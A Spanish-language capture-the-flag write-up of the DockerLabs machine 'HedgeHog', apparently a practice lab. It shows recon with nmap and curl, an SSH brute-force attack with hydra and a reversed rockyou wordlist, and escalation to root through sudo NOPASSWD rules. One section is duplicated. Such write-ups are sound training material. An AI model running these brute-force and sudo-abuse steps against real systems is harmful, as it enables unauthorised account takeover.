# HedgeHog - DockerLabs

## Creada por: AnkbNikas

##Información: 
- Laboratorio para practicar fuerza bruta SSH y escalada de privilegios mediante movimiento entre usuarios.

## Información general

- Plataforma: DockerLabs

![Información general](Evidencias/Inicio.png)

- Dificultad: Muy fácil
- Sistema operativo: Linux
- Fecha: 03/12/2026
- Estado: En progreso

## Verificación de conectividad

```
┌──(kali㉿kali)-[~/Documentos/DOCKER-LABS/hedgehog]
└─$ ping 172.17.0.2        
PING 172.17.0.2 (172.17.0.2) 56(84) bytes of data.
64 bytes from 172.17.0.2: icmp_seq=1 ttl=64 time=0.106 ms
64 bytes from 172.17.0.2: icmp_seq=2 ttl=64 time=0.039 ms
64 bytes from 172.17.0.2: icmp_seq=3 ttl=64 time=0.079 ms
64 bytes from 172.17.0.2: icmp_seq=4 ttl=64 time=0.049 ms
64 bytes from 172.17.0.2: icmp_seq=5 ttl=64 time=0.094 ms
64 bytes from 172.17.0.2: icmp_seq=6 ttl=64 time=0.095 ms
^C
--- 172.17.0.2 ping statistics ---
6 packets transmitted, 6 received, 0% packet loss, time 5104ms
rtt min/avg/max/mdev = 0.039/0.077/0.106/0.024 ms

```

## 1. Reconocimiento

- Comando usado
```
┌──(kali㉿kali)-[~/Documentos/DOCKER-LABS/hedgehog]
└─$ nmap -p- --open -sV -sC 172.17.0.2
```
- Resultado
```
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 9.6p1 Ubuntu 3ubuntu13.5 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   256 34:0d:04:25:20:b6:e5:fc:c9:0d:cb:c9:6c:ef:bb:a0 (ECDSA)
|_  256 05:56:e3:50:e8:f4:35:96:fe:6b:94:c9:da:e9:47:1f (ED25519)
80/tcp open  http    Apache httpd 2.4.58 ((Ubuntu))
|_http-server-header: Apache/2.4.58 (Ubuntu)
|_http-title: Site doesn't have a title (text/html).
MAC Address: 6A:E7:1F:CB:C5:2F (Unknown)
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 7.41 seconds
```
## 2. Enumeración

### 2.1 Escaneo de puertos y servicios con Nmap

Se realizó un escaneo de todos los puertos TCP para identificar aquellos que se encontraban abiertos, así como los servicios y versiones que estaban ejecutándose.

**Comando utilizado:**

```bash
nmap -p- --open -sV -sC 172.17.0.2
```

**Resultados obtenidos:**

```text
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 9.6p1 Ubuntu 3ubuntu13.5 (Ubuntu Linux; protocol 2.0)
80/tcp open  http    Apache httpd 2.4.58 ((Ubuntu))
|_http-server-header: Apache/2.4.58 (Ubuntu)
|_http-title: Site doesn't have a title (text/html).
```

**Análisis de resultados:**

Se identificaron dos puertos abiertos:

* **Puerto 22 (SSH):** ejecuta OpenSSH 9.6p1 sobre Ubuntu. Permite conexiones remotas mediante SSH.
* **Puerto 80 (HTTP):** ejecuta Apache 2.4.58 sobre Ubuntu. Aloja un servicio web sin título configurado.
### 2.2 Enumeración Web (Puerto 80)

Se identificaron las tecnologías del servidor web mediante `whatweb` y se inspeccionó el contenido de la página principal utilizando `curl`.

**Comandos utilizados:**

```bash
whatweb 172.17.0.2:80
curl -s [http://172.17.0.2:80](http://172.17.0.2:80)
```

**Resultados obtenidos:**

```text
[http://172.17.0.2:80](http://172.17.0.2:80) [200 OK] Apache[2.4.58], Country[RESERVED][ZZ], HTTPServer[Ubuntu Linux][Apache/2.4.58 (Ubuntu)], IP[172.17.0.2]
```

```text
tails
```
**Análisis de resultados:**

- **Puerto 80 (HTTP):** responde con estado `200 OK` ejecutando Apache 2.4.58 sobre Ubuntu sin frameworks adicionales expuestos.
- **Respuesta del servidor (`/`):** devuelve únicamente la cadena `tails`, lo cual apunta a un posible nombre de usuario válido para enumerar o realizar fuerza bruta sobre el servicio SSH.

### 2.3 Validación manual de usuario en SSH

A partir del posible nombre de usuario identificado en la enumeración web (`tails`), se verifica si el servicio SSH acepta intentos de autenticación para dicha cuenta mediante pruebas manuales con credenciales comunes (`admin`, `root`):

```bash
┌──(kali㉿kali)-[~/Documentos/DOCKER-LABS/hedgehog]
└─$ ssh tails@172.17.0.2
tails@172.17.0.2's password: 
Permission denied, please try again.
tails@172.17.0.2's password: 
Permission denied, please try again.
```

### 2.3 Validación manual de usuario en SSH

A partir del posible nombre de usuario identificado en la enumeración web (`tails`), se verifica si el servicio SSH acepta intentos de autenticación para dicha cuenta mediante pruebas manuales con credenciales comunes (`admin`, `root`):

```bash
┌──(kali㉿kali)-[~/Documentos/DOCKER-LABS/hedgehog]
└─$ ssh tails@172.17.0.2
tails@172.17.0.2's password: 
Permission denied, please try again.
tails@172.17.0.2's password: 
Permission denied, please try again.
```

#### Resumen de la prueba

| Parámetro | Detalle |
| :--- | :--- |
| **Servicio objetivo** | SSH (`22/tcp`) |
| **Usuario probado** | `tails` |
| **Credenciales probadas** | `admin`, `root` |
| **Estado del servicio** | Autenticación por contraseña habilitada (`Permission denied`) |

> **Conclusión:** El servicio SSH solicita contraseña para el usuario `tails` sin rechazar la conexión, lo que confirma un vector viable para ejecutar un ataque de fuerza bruta automatizado con diccionario.

## 🔑 3. Explotación (Acceso Inicial)

### 3.1 Ataque de fuerza bruta inicial con Hydra

En primera instancia, se ejecutó `hydra` contra el servicio SSH utilizando el diccionario `rockyou.txt` en su orden estándar para el usuario `tails`. Sin embargo, la velocidad de procesamiento (~200 intentos/minuto) proyectaba un tiempo excesivo de ejecución (más de 1,000 horas), por lo que se interrumpió el proceso:

```bash
┌──(kali㉿kali)-[~/Documentos/DOCKER-LABS/hedgehog]
└─$ hydra -l tails -P /usr/share/wordlists/rockyou.txt ssh://172.17.0.2
Hydra v9.7 (c) 2023 by van Hauser/THC & David Maciejak - Please do not use in military or secret service organizations, or for illegal purposes (this is non-binding, these *** ignore laws and ethics anyway).

Hydra ([https://github.com/vanhauser-thc/thc-hydra](https://github.com/vanhauser-thc/thc-hydra)) starting at 2026-12-13 12:53:17
[WARNING] Many SSH configurations limit the number of parallel tasks, it is recommended to reduce the tasks: use -t 4
[WARNING] Restorefile (you have 10 seconds to abort... (use option -I to skip waiting)) from a previous session found, to prevent overwriting, ./hydra.restore
[DATA] max 16 tasks per 1 server, overall 16 tasks, 14344399 login tries (l:1/p:14344399), ~896525 tries per task
[DATA] attacking ssh://172.17.0.2:22/
[STATUS] 241.00 tries/min, 241 tries in 00:01h, 14344159 to do in 991:60h, 15 active
[STATUS] 226.67 tries/min, 680 tries in 00:03h, 14343723 to do in 1054:42h, 12 active
[STATUS] 202.00 tries/min, 1414 tries in 00:07h, 14342989 to do in 1183:25h, 12 active
^CThe session file ./hydra.restore was written. Type "hydra -R" to resume session.
```

---

### 3.2 Optimización del diccionario y obtención de credenciales

Para reducir el tiempo de búsqueda, se invirtió el orden de `rockyou.txt` con `tac` y se limpiaron los espacios en blanco iniciales mediante `sed`, guardando el resultado en `rockyou_invertido.txt`. Posteriormente, se relanzó el ataque con `hydra`, logrando encontrar la contraseña válida en apenas **32 segundos**:

```bash
┌──(kali㉿kali)-[~/Documentos/DOCKER-LABS/hedgehog]
└─$ tac /usr/share/wordlists/rockyou.txt | sed 's/^[[:space:]]*//' > rockyou_invertido.txt

┌──(kali㉿kali)-[~/Documentos/DOCKER-LABS/hedgehog]
└─$ hydra -l tails -P rockyou_invertido.txt ssh://172.17.0.2 
Hydra v9.7 (c) 2023 by van Hauser/THC & David Maciejak - Please do not use in military or secret service organizations, or for illegal purposes (this is non-binding, these *** ignore laws and ethics anyway).

Hydra ([https://github.com/vanhauser-thc/thc-hydra](https://github.com/vanhauser-thc/thc-hydra)) starting at 2026-12-13 13:15:30
[WARNING] Many SSH configurations limit the number of parallel tasks, it is recommended to reduce the tasks: use -t 4
[WARNING] Restorefile (you have 10 seconds to abort... (use option -I to skip waiting)) from a previous session found, to prevent overwriting, ./hydra.restore
[DATA] max 16 tasks per 1 server, overall 16 tasks, 14344389 login tries (l:1/p:14344389), ~896525 tries per task
[DATA] attacking ssh://172.17.0.2:22/
[22][ssh] host: 172.17.0.2   login: tails   password: 3117548331
1 of 1 target successfully completed, 1 valid password found
[WARNING] Writing restore file because 1 final worker threads did not complete until end.
[ERROR] 1 target did not resolve or could not be connected
[ERROR] 0 target did not complete
Hydra ([https://github.com/vanhauser-thc/thc-hydra](https://github.com/vanhauser-thc/thc-hydra)) finished at 2026-12-13 13:16:02
```

#### Credenciales obtenidas

| Servicio | Puerto | Usuario | Contraseña |
| :--- | :---: | :---: | :---: |
| **SSH** | `22/tcp` | `tails` | `3117548331` |


### 3.3 Acceso inicial vía SSH

Con las credenciales obtenidas (`tails:3117548331`), se establece una sesión remota por SSH hacia la máquina objetivo:

```bash
┌──(kali㉿kali)-[~/Documentos/DOCKER-LABS/hedgehog]
└─$ ssh tails@172.17.0.2
tails@172.17.0.2's password: 
Welcome to Ubuntu 24.04.1 LTS (GNU/Linux 7.1.5+kali-amd64 x86_64)
Last login: Sun Dec 13 19:33:08 2026 from 172.17.0.1
tails@be8b05d3a9ca:~$ whoami
tails
tails@be8b05d3a9ca:~$ pwd
/home/tails
```

---

## 🚀 4. Escalada de Privilegios

### 4.1 Enumeración interna y movimiento lateral (`tails` → `sonic`)

Una vez dentro del sistema, se enumeran los usuarios registrados en `/etc/passwd` y se verifican los permisos asignados mediante `sudo -l`:

```bash
tails@be8b05d3a9ca:~$ cut -d: -f1 /etc/passwd
root
daemon
...
ubuntu
sonic
tails

tails@be8b05d3a9ca:~$ sudo -l
User tails may run the following commands on be8b05d3a9ca:
    (sonic) NOPASSWD: ALL
```

Se observa que el usuario `tails` tiene permisos para ejecutar cualquier comando como el usuario `sonic` sin necesidad de contraseña (`NOPASSWD: ALL`). Se aprovecha este permiso para obtener una shell interactiva como `sonic`:

```bash
tails@be8b05d3a9ca:~$ sudo -u sonic bash
sonic@be8b05d3a9ca:/home/tails$ whoami
sonic
```

---

### 4.2 Escalada a administrador (`sonic` → `root`)

Ya posicionados como `sonic`, se vuelven a listar los privilegios `sudo` disponibles para esta cuenta:

```bash
sonic@be8b05d3a9ca:/home/tails$ sudo -l
User sonic may run the following commands on be8b05d3a9ca:
    (ALL) NOPASSWD: ALL
```

El usuario `sonic` cuenta con permisos totales de administrador sin contraseña (`(ALL) NOPASSWD: ALL`), lo que permite elevar privilegios directamente a `root`:

```bash
sonic@be8b05d3a9ca:/home/tails$ sudo bash
root@be8b05d3a9ca:/home/tails# whoami
root
```

---

## 🏁 Resumen de la Cadena de Compromiso

| Fase | Vector / Técnica | Resultado |
| :--- | :--- | :--- |
| **1. Enumeración Web** | Inspección HTTP en puerto `80` (`curl`) | Identificación del usuario `tails` |
| **2. Acceso Inicial** | Fuerza bruta SSH con `hydra` y `rockyou` invertido | Obtención de credenciales `tails:3117548331` |
| **3. Movimiento Lateral** | Abuso de permisos `sudo -u sonic bash` (`NOPASSWD`) | Compromiso del usuario `sonic` |
| **4. Escalada a Root** | Abuso de permisos `sudo bash` (`(ALL) NOPASSWD: ALL`) | Control total del sistema como `root` |
